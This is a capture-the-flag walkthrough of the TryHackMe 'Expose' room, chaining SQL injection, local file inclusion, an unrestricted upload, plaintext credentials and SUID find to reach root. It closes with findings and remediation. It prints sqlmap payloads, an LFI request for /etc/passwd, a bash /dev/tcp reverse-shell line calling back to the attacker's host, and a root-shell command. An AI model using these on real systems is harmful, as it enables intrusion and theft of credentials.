# Expose | TryHackMe

| | |
|---|---|
| **Platform** | TryHackMe |
| **Room** | Expose |
| **Difficulty** | Easy |
| **Category** | Web, Chained Exploitation |
| **Vulnerabilities** | SQL Injection, Local File Inclusion, Unrestricted File Upload, Plaintext Credential Storage, SUID Privilege Escalation |
| **Tools** | nmap, gobuster, Firefox DevTools, FoxyProxy, Burp Suite, sqlmap, netcat, ssh |
| **Target** | `10.81.130.41` (AttackBox IP changed across sessions: `10.82.86.209` → `10.82.180.68`'s scan → `10.81.70.123` for the final run) |
| **Date** | 27 December 2026 |

## Summary

The box exposes Apache on a non-standard port behind a bare "EXPOSED" landing page, with FTP, SSH, DNS and MQTT also open. Directory brute-forcing finds a decoy `/admin/` portal and `phpmyadmin`. Fuzzing numbered `admin_<n>` folders finds the real portal at `/admin_101/`, whose login is SQL-injectable. Dumping the database's `config` table gives a cracked password and two more hidden paths — one a Local File Inclusion bug that leaks `/etc/passwd` and a username starting with `z`. Logging in as that user unlocks a file-upload page with no server-side extension check, which gives a PHP web shell and a `www-data` reverse shell. A world-readable text file in that user's home directory stores their SSH password in plaintext. SSH access with those credentials, followed by a SUID `find` binary, gives a root shell.

**Attack chain:** nmap full port scan → gobuster (finds decoy `/admin/`) → fuzz `admin_<n>` (finds real `/admin_101/`) → SQL injection in login → database dump (cracked password + 2 hidden paths) → LFI via hidden GET-parameter hint (`/etc/passwd` → username `zeamkish`) → unrestricted file upload (Burp filename swap) → PHP reverse shell as `www-data` → plaintext SSH creds in home directory → SSH as `zeamkish` (user flag) → SUID `find` → root shell (root flag)

## Walkthrough

### 1. First look at the target

Opened the machine's IP directly in Firefox on the AttackBox. Before anything else, tried an IDOR by guessing at the URL with no login at all — this failed immediately, since the site needs a session first. Set that aside and moved to proper enumeration.

### 2. Full port scan

A first gobuster run against port 80 came back with `connection refused`, meaning nothing listens there. Ran a full TCP port scan instead of assuming the default ports:

```bash
nmap -sV -sC -p- --min-rate 5000 10.81.130.41
```

Result:

```
21/tcp   open  ftp      vsftpd 3.0.3
22/tcp   open  ssh      OpenSSH 8.2p1 Ubuntu 4ubuntu0.7
53/tcp   open  domain   ISC BIND 9.16.1
1337/tcp open  http     Apache httpd 2.4.41 ((Ubuntu))
|_http-title: EXPOSED
1883/tcp open  mqtt     mosquitto 1.6.9
```

The web server is on **port 1337**, not 80/443 — that's the whole reason the first gobuster attempt failed. FTP (21), SSH (22) and DNS (53) were noted as side leads but not needed for the final path; MQTT (1883) allowed anonymous subscription (`mosquitto_sub -h 10.81.130.41 -t '#' -v`) but only returned broker `$SYS` stats, nothing useful.

![nmap full port scan output](images/01-nmap-ports.png)

### 3. Visiting the web page on port 1337

```
http://10.81.130.41:1337/
```

The page shows a single bold heading: **"EXPOSED"**. Nothing else — no links, no visible content, no forms. Viewed the page source (`Ctrl+U`): confirmed it's just a static HTML page with the title and `<h1>`, no clues in the markup itself. This meant the real content had to be in hidden directories.

### 4. Directory brute-force with the common wordlist

```bash
gobuster dir -u http://10.81.130.41:1337/ -w /usr/share/wordlists/dirb/common.txt -x php,txt -t 50
```

Full relevant output:

```
/admin            (Status: 301) [--> http://10.81.130.41:1337/admin/]
/htpasswd.txt     (Status: 403)
/htpasswd.php     (Status: 403)
/htpasswd         (Status: 403)
/htaccess.txt     (Status: 403)
/htaccess.php     (Status: 403)
/htaccess         (Status: 403)
/hta.txt          (Status: 403)
/php              (Status: 403)
/hta.php          (Status: 403)
/hta              (Status: 403)
/index.php        (Status: 200) [Size: 91]
/index.php        (Status: 200) [Size: 91]
/javascript       (Status: 301) [--> http://10.81.130.41:1337/javascript/]
/phpmyadmin       (Status: 301) [--> http://10.81.130.41:1337/phpmyadmin/]
/server-status    (Status: 403)
```

The `403` hits are default Apache-protected files (`.htaccess`/`.htpasswd`) and not useful. `/javascript` is a standard asset folder. Two hits worth opening: `/admin/` and `/phpmyadmin/`.

![gobuster common.txt results](images/02-gobuster-common.png)

### 5. Opening `/admin/` — the decoy

```
http://10.81.130.41:1337/admin/
```

The page renders as an "Admin Portal" login form: an email field, a password field, and a "Continue" button, with the on-page heading reading **"Is this the right admin portal?"**.

Viewed the page source with `view-source:http://10.81.130.41:1337/admin/`:

```html
<title>Admin Portal</title>
<meta name="description" content="Is this the right admin portal?">
...
<h1 class="p-3">Is this the right admin portal?</h1>
<input type="email" name="email" ... placeholder="Email Address">
<input type="password" name="password" ... placeholder="Password">
<button class="btn btn-primary ..." id="login">Continue</button>
```

Critically: there is **no `<form>` tag** wrapping these inputs, and no inline script wires the `id="login"` button to any request. Checked the one linked script:

```bash
curl http://10.81.130.41:1337/admin/assets/core.js
```

This turned out to be the bundled **Typewriter.js** animation library — unrelated to form submission. Confirmed by testing the login in the browser with DevTools Network tab open: clicking "Continue" fires **no network request at all**. This page is a decoy; the title's question is the room's own hint that another admin page exists.

![decoy admin page in browser](images/03-admin-decoy-page.png)
![decoy admin page view-source, no form tag](images/03b-admin-decoy-source.png)

### 6. Fuzzing for the real admin portal

Since the decoy's own copy asks "is this the **right** admin portal?", the real one is likely a numbered sibling folder. Fuzzed `admin_0` through `admin_999`:

```bash
echo 'admin_{GOBUSTER}' > pattern.txt
seq 0 999 > numbers.txt
gobuster dir -u http://10.81.130.41:1337/ -w numbers.txt -p pattern.txt -t 50
```

```
/admin_101   (Status: 301) [--> http://10.81.130.41:1337/admin_101/]
```

Opened it:

```
http://10.81.130.41:1337/admin_101/
```

Same visual layout (email, password, Continue), but this time clicking Continue with test values (`hacker@root.thm` / a dummy password) produced a **JavaScript `error` alert popup**, visible proof the page actually processes input server-side — unlike the decoy.

![admin_101 fuzzing hit in gobuster](images/04-admin101-fuzz.png)
![admin_101 error popup on submit](images/04b-admin101-error-popup.png)

### 7. Capturing the real login request

Opened Firefox DevTools → **Network** tab, clicked Continue again, and inspected the resulting POST request:

```
POST http://10.81.130.41:1337/admin_101/includes/user_login.php
Status: 200 OK
Body: email=hacker@root.thm&password=test
```

This is the exact endpoint and parameter set used for every following sqlmap command.

![Network tab showing the POST to user_login.php](images/05-network-post-request.png)

### 8. Confirming and exploiting SQL injection

```bash
sqlmap -u "http://10.81.130.41:1337/admin_101/includes/user_login.php" \
  --data "email=hacker@root.thm&password=test" -p email --batch --dbs
```

sqlmap confirmed `email` (POST) was injectable with three techniques, all MySQL ≥ 5.6:

```
Parameter: email (POST)
  Type: boolean-based blind
  Title: MySQL AND boolean-based blind - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)
  Payload: email=hacker@root.thm' AND EXTRACTVALUE(9649,CASE WHEN (9649=9649) THEN 9649 ELSE 0x3A END)-- kMKa&password=test

  Type: error-based
  Title: MySQL >= 5.6 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (GTID_SUBSET)
  Payload: email=hacker@root.thm' AND GTID_SUBSET(CONCAT(0x716b627a71,(SELECT ...)),0x716b6b7a71),5160)-- VoPY&password=test

  Type: time-based blind
  Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
  Payload: email=hacker@root.thm' AND (SELECT 6262 FROM (SELECT(SLEEP(5)))vHBD...)-- UtLu&password=test

back-end DBMS: MySQL >= 5.6
web server operating system: Linux Ubuntu 19.10 or 20.04 or 20.10
web application technology: Apache 2.4.41
```

```
available databases [6]:
[*] expose
[*] information_schema
[*] mysql
[*] performance_schema
[*] phpmyadmin
[*] sys
```

`information_schema`, `mysql`, `performance_schema`, `phpmyadmin` and `sys` are default MySQL/phpMyAdmin schemas — only `expose` is the application's own database.

![sqlmap confirming injection, payloads and database names](images/06-sqlmap-injection.png)

### 9. Dumping the `expose` database

```bash
sqlmap -u "http://10.81.130.41:1337/admin_101/includes/user_login.php" \
  --data "email=hacker@root.thm&password=test" -p email --batch -D expose --dump
```

sqlmap found and dumped a table called `config` (2 entries), and **cracked the hash itself** with its bundled wordlist mid-dump:

```
[INFO] cracked password 'easytohack' for hash '69c66901194a6486176e81f5945b8929'

Database: expose
Table: config
[2 entries]
+----+---------------------------+-------------------------------------------------------------+
| id | url                       | password                                                     |
+----+---------------------------+-------------------------------------------------------------+
| 1  | /file1010111/index.php    | 69c66901194a6486176e81f5945b8929 (easytohack)                |
| 3  | /upload-cv00101011/index.php | // ONLY ACCESSIBLE THROUGH USERNAME STARTING WITH Z       |
+----+---------------------------+-------------------------------------------------------------+
```

This dump gave three things at once: a cracked plaintext password (`easytohack`), a second hidden URL path, and a condition on how to reach it (username starting with `z`).

![sqlmap dumping config table with cracked password](images/07-sqlmap-dump-config.png)

### 10. Opening the first hidden page, `/file1010111/`

```
http://10.81.130.41:1337/file1010111/index.php
```

Shows a "Please enter the password:" form. Entered `easytohack` and submitted. The page that loads afterward shows, under an "Admin Access" heading, the plain text:

> Parameter Fuzzing is also important :) or Can you hide DOM elements?

![file1010111 password prompt](images/08-file1010111-password-prompt.png)
![file1010111 hint page after login](images/08b-file1010111-hint-page.png)

### 11. Reading the real hint in the hidden DOM element

The on-page text hints at a hidden DOM element. Fetched the raw HTML with the password POSTed, rather than relying on the rendered page:

```bash
curl -s http://10.81.130.41:1337/file1010111/index.php -d "password=easytohack" | grep -iE "none|hidden|GET"
```

```html
<p class="mb-4"><strong>Parameter Fuzzing is also important :)  or Can you hide DOM elements?</strong></p>
<span style="display: none;">Hint: Try file or view as GET parameters?</span>
```

A `<span style="display: none;">` held the real hint, invisible in the rendered page but present in the raw HTML — confirming the parameter names to test: `file` or `view`.

![curl output revealing the display:none hint span](images/09-hidden-span-hint.png)

### 12. Exploiting the Local File Inclusion

```bash
curl -s "http://10.81.130.41:1337/file1010111/index.php?file=/etc/passwd" -d "password=easytohack"
```

`file` worked on the first try and returned the entire `/etc/passwd` of the target, rendered inside the page's existing layout (`<p>root:x:0:0:root:/root:/bin/bash` and on down through all system accounts).

Filtered specifically for the user starting with `z`, as the database hint required:

```bash
curl -s "http://10.81.130.41:1337/file1010111/index.php?file=/etc/passwd" -d "password=easytohack" | grep "^z"
```

```
zeamkish:x:1001:1001:Zeam Kish,1,1,:/home/zeamkish:/bin/bash
```

UID 1001 with `/bin/bash` confirmed this is a real, interactive local user — **`zeamkish`** — not a system/service account.

![LFI output showing full /etc/passwd](images/10-lfi-full-passwd.png)
![grep isolating the zeamkish line](images/10b-lfi-zeamkish-user.png)

### 13. Opening the second hidden page, `/upload-cv00101011/`

```
http://10.81.130.41:1337/upload-cv00101011/index.php
```

Per the database hint, this page only unlocks for a username starting with `z`. Entered **`zeamkish`** and was let through to a **"File Upload"** page: a "Browse…" file picker and an "Upload" button, under the same "Admin Access" header styling as the other admin pages.

![upload-cv00101011 login gate](images/11-upload-page-username-gate.png)
![File Upload form after entering zeamkish](images/11b-upload-page-form.png)

### 14. Preparing the PHP reverse shell

```bash
cd /root
cat > shell.php << 'EOF'
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/10.81.70.123/4444 0>&1'"); ?>
EOF
cp shell.php shell.png
```

(The AttackBox's own default copy of `php-reverse-shell.php` was not present on this particular box instance, so a minimal one-liner reverse shell was written by hand instead. `10.81.70.123` was the AttackBox's own IP for that session, shown in the top-right corner of the GUI.)

Renamed the copy to `shell.png` purely to get past the client-side filename check on upload — the actual bytes are still PHP.

### 15. Starting the listener

```bash
nc -lvnp 4444
```

Left this running in its own terminal for the rest of the attack.

### 16. Uploading and swapping the extension in Burp

1. Opened Burp Suite (Temporary project → Start Burp), set **Proxy → Intercept on**.
2. In Firefox, clicked the FoxyProxy icon and switched to the **Burp** proxy profile.
3. On the upload page, clicked Browse, selected `/root/shell.png`, then clicked Upload.
4. Burp caught the intercepted multipart POST to `/upload-cv00101011/index.php`:

```
POST /upload-cv00101011/index.php HTTP/1.1
Host: 10.81.130.41:1337
...
------geckoformboundary46b3e01fb8b9e8d4b28e7cbad587e510
Content-Disposition: form-data; name="file"; filename="shell.png"
Content-Type: image/png

<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/10.81.70.123/4444 0>&1'"); ?>
------geckoformboundary46b3e01fb8b9e8d4b28e7cbad587e510--
```

5. In the request editor, changed only the filename:

```
filename="shell.png"   →   filename="shell.php"
```

(`Content-Type: image/png` was left untouched — the server never checked it.)

6. Clicked **Send** (worked directly from the Repeater tab, after first using Intercept to confirm the request shape), then switched **Intercept off** in the Proxy tab so the browser could keep working normally.

![Burp intercepted upload request before the edit](images/12-burp-intercepted-request.png)
![Burp request with filename changed to shell.php](images/12b-burp-filename-swapped.png)

### 17. Reading the upload response for the storage path

The HTTP response to the upload (viewed in Burp's Response tab, and matching what rendered in the browser) contained another `display: none` hint, same pattern as before:

```html
<main class="mx-auto py-8 min-h-[80vh] flex items-center justify-center gap-10 flex-col xl:flex-row">
  <h1>
    File uploaded successfully! Maybe look in source
    code to see the path<span style="display: none;">
    in /upload_thm_1001 folder</span>
  </h1>
```

This confirmed the extension was never validated server-side, and disclosed exactly where the uploaded file landed: `/upload_thm_1001/`.

![upload success response with hidden folder path](images/13-upload-success-hidden-path.png)

### 18. Triggering the shell

With the netcat listener still open, requested the uploaded file directly:

```bash
curl http://10.81.130.41:1337/upload-cv00101011/upload_thm_1001/shell.php
```

The request hung (expected — the reverse shell blocks), and the listener caught the connection:

```
Listening on 0.0.0.0 4444
Connection received on 10.81.130.41 41274
bash: cannot set terminal process group (795): Inappropriate ioctl for device
bash: no job control in this shell
www-data@ip-10-81-130-41:/var/www/html/upload-cv00101011/upload_thm_1001$
```

Landed as **`www-data`**. Upgraded to a fuller shell:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
id
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

![reverse shell callback as www-data](images/14-reverse-shell-wwwdata.png)

### 19. Finding plaintext SSH credentials

```bash
cat /home/zeamkish/*.txt
```

```
cat: /home/zeamkish/flag.txt: Permission denied
SSH CREDS
zeamkish
easytohack@123
```

`flag.txt` itself was not readable as `www-data` (owned by `zeamkish`, no world-read), but a second, world-readable text file in the same home directory stored the user's SSH password in **plaintext**: `easytohack@123`.

![cat output showing SSH CREDS file contents](images/15-plaintext-ssh-creds.png)

### 20. Logging in over SSH and grabbing the user flag

```bash
ssh zeamkish@10.81.130.41
```

Accepted the host key (`yes`), entered `easytohack@123` at the password prompt (first attempt failed due to a bad paste — a direct `Ctrl+Shift+V` paste, rather than typing the `@` by hand, worked on the retry). Once in:

```bash
cat ~/flag.txt
```

```
THM{USER_FLAG_1231_EXPOSE}
```

![zeamkish SSH session with user flag](images/16-user-flag.png)

### 21. Privilege escalation via SUID `find`

```bash
find / -perm -4000 -type f 2>/dev/null
```

```
/usr/bin/find
```

(along with the normal baseline: `passwd`, `su`, `sudo`, `mount`, `umount`, `chsh`, `chfn`, `newgrp`, `gpasswd`). `/usr/bin/find` carrying the SUID bit is **not** a default Ubuntu permission — this is the deliberate privilege-escalation vector. Also checked `sudo -l`, which returned nothing usable for `zeamkish`.

Abused the SUID bit directly (listed on GTFOBins under `find`'s SUID entry):

```bash
/usr/bin/find . -exec /bin/bash -p \; -quit
```

```
bash-5.0# whoami
root
bash-5.0# ls -la /root
total 48
drwx------  6 root root 4096 Apr 26  2026 .
drwxr-xr-x 20 root root 4096 Dec 27 20:53 ..
-rw-------  1 root root  468 Apr 26  2026 .bash_history
-rw-r--r--  1 root root 3106 Dec  5  2019 .bashrc
drwx------  2 root root 4096 Apr 26  2026 .cache
drwxr-xr-x  3 root root 4096 Jun  2  2023 .local
-rw-------  1 root root   13 May 25  2023 .mysql_history
-rw-r--r--  1 root root  161 Dec  5  2019 .profile
drwx------  2 root root 4096 Apr 26  2026 .ssh
-rw-------  1 root root 1465 Apr 26  2026 .viminfo
-rw-r--r--  1 root root   23 Jun 11  2023 flag.txt
drwxr-xr-x  4 root root 4096 May 25  2023 snap
bash-5.0# cat /root/flag.txt
THM{ROOT_EXPOSED_1001}
```

`euid=0(root)` confirmed immediately after the `-exec` call (visible via `id` before even dropping into the shell), then `whoami` and the flag confirmed full root access.

![SUID find list and root shell with both whoami and root flag](images/17-root-shell-and-flag.png)

## Findings

| # | Finding | Reference | Impact |
|---|---|---|---|
| 1 | Guessable decoy vs. real admin portal naming (`/admin/` vs `/admin_101/`), discoverable only by fuzzing numbered siblings | CWE-200 Information Exposure | Wastes attacker time on the decoy but is trivially bypassed with a numeric fuzz list |
| 2 | SQL injection in the `email` POST parameter of `/admin_101/includes/user_login.php` | CWE-89, OWASP A03:2021 Injection | Unauthenticated full read access to the backend MySQL database |
| 3 | MD5 password hashing with no salt | CWE-916 Use of Password Hash With Insufficient Computational Effort | Cracked instantly by sqlmap's own bundled wordlist mid-dump |
| 4 | Local File Inclusion via an undocumented `file`/`view` GET parameter, disclosed only in a CSS-hidden hint | CWE-98, OWASP A01:2021 Broken Access Control | Arbitrary file read as the web server user; leaked `/etc/passwd` and a valid local username |
| 5 | Sensitive data and hints (the LFI parameter name, the upload storage path) hidden only via `display: none` CSS, not removed from the HTML | CWE-200 Information Exposure | Trivially recovered by reading raw HTML/HTTP responses instead of the rendered page |
| 6 | Unrestricted file upload — the `.png`/`.jpg` extension check exists only in client-side JavaScript, never re-verified server-side | CWE-434 Unrestricted Upload of File with Dangerous Type, OWASP A04:2021 Insecure Design | Remote code execution as `www-data` via an uploaded PHP web shell |
| 7 | SSH password (`easytohack@123`) stored in plaintext in a world-readable file inside the user's own home directory | CWE-256 Unprotected Storage of Credentials, CWE-732 Incorrect Permission Assignment | Any local account or compromised web process can read and reuse a valid SSH login |
| 8 | SUID bit set on `/usr/bin/find`, a GTFOBins-listed binary | CWE-271 Privilege Dropping / Lowering Errors | Any local, unprivileged user escalates directly to root with a single command |

**Root cause:** the application repeats the same mistake at every layer of the stack — it hides sensitive logic and data on the client side (JavaScript upload checks, CSS-hidden hints and parameter names) instead of enforcing anything server-side, and the underlying host compounds this with unsalted hashing, a plaintext credential file, and a dangerous SUID binary that together turn one web bug into full root.

## Remediation

1. Parameterize all SQL queries (prepared statements / an ORM) instead of concatenating user input into the query string, closing the injection in `user_login.php`.
2. Hash passwords with bcrypt or argon2 and a per-user salt — never unsalted MD5.
3. Validate and canonicalize any user-supplied file path on the server; never let a GET parameter select an arbitrary filesystem path. Use an allow-list of file IDs instead of raw paths, e.g. `?file=1` mapped server-side to a fixed path.
4. Never rely on CSS (`display: none`) or client-side JavaScript to hide data or logic that must stay secret — anything shipped to the browser, rendered or not, must be treated as public.
5. Validate uploaded files server-side by content (MIME sniffing / magic bytes), not by the client-supplied filename or `Content-Type` header; store uploads outside the webroot or in a location with PHP execution disabled, and rename uploads to non-guessable names on save.
6. Never store credentials in plaintext files on disk; use a secrets manager, environment variables with restricted access, or at minimum file permissions limited to the owning user (`chmod 600`).
7. Regularly audit SUID binaries (`find / -perm -4000`) and strip the bit from anything not strictly required for the system to function — `find`, `vim`, `nano`, `cp`, `python` and similar general-purpose tools should never carry it.

## Lessons Learned

- A web server doesn't have to live on 80/443 — a full `-p-` nmap scan found it on 1337 after the default-port gobuster run came back with `connection refused`.
- A decoy page whose own copy asks "is this the **right** page?" is a direct hint to fuzz for a numbered or renamed sibling, not a dead end to walk away from.
- `display: none` in HTML is not a security boundary — reading the raw page source or HTTP response via `curl`/Burp surfaced two separate hidden hints that the rendered page never showed.
- Client-side (JavaScript) file-type validation is purely cosmetic; Burp's Repeater/Intercept let the real, server-accepted request be rebuilt by hand with a different filename.
- One SQL injection dump can hand over far more than login credentials — the `config` table also leaked two otherwise-unguessable URL paths and an access condition (username starting with `z`).
- SUID `find` is one of the fastest and most common privilege-escalation paths on Linux; `find / -perm -4000 -type f 2>/dev/null` is worth running as one of the very first commands on any new shell.

---

<div align="center">

**Author | Gresa Hisa**

</div>
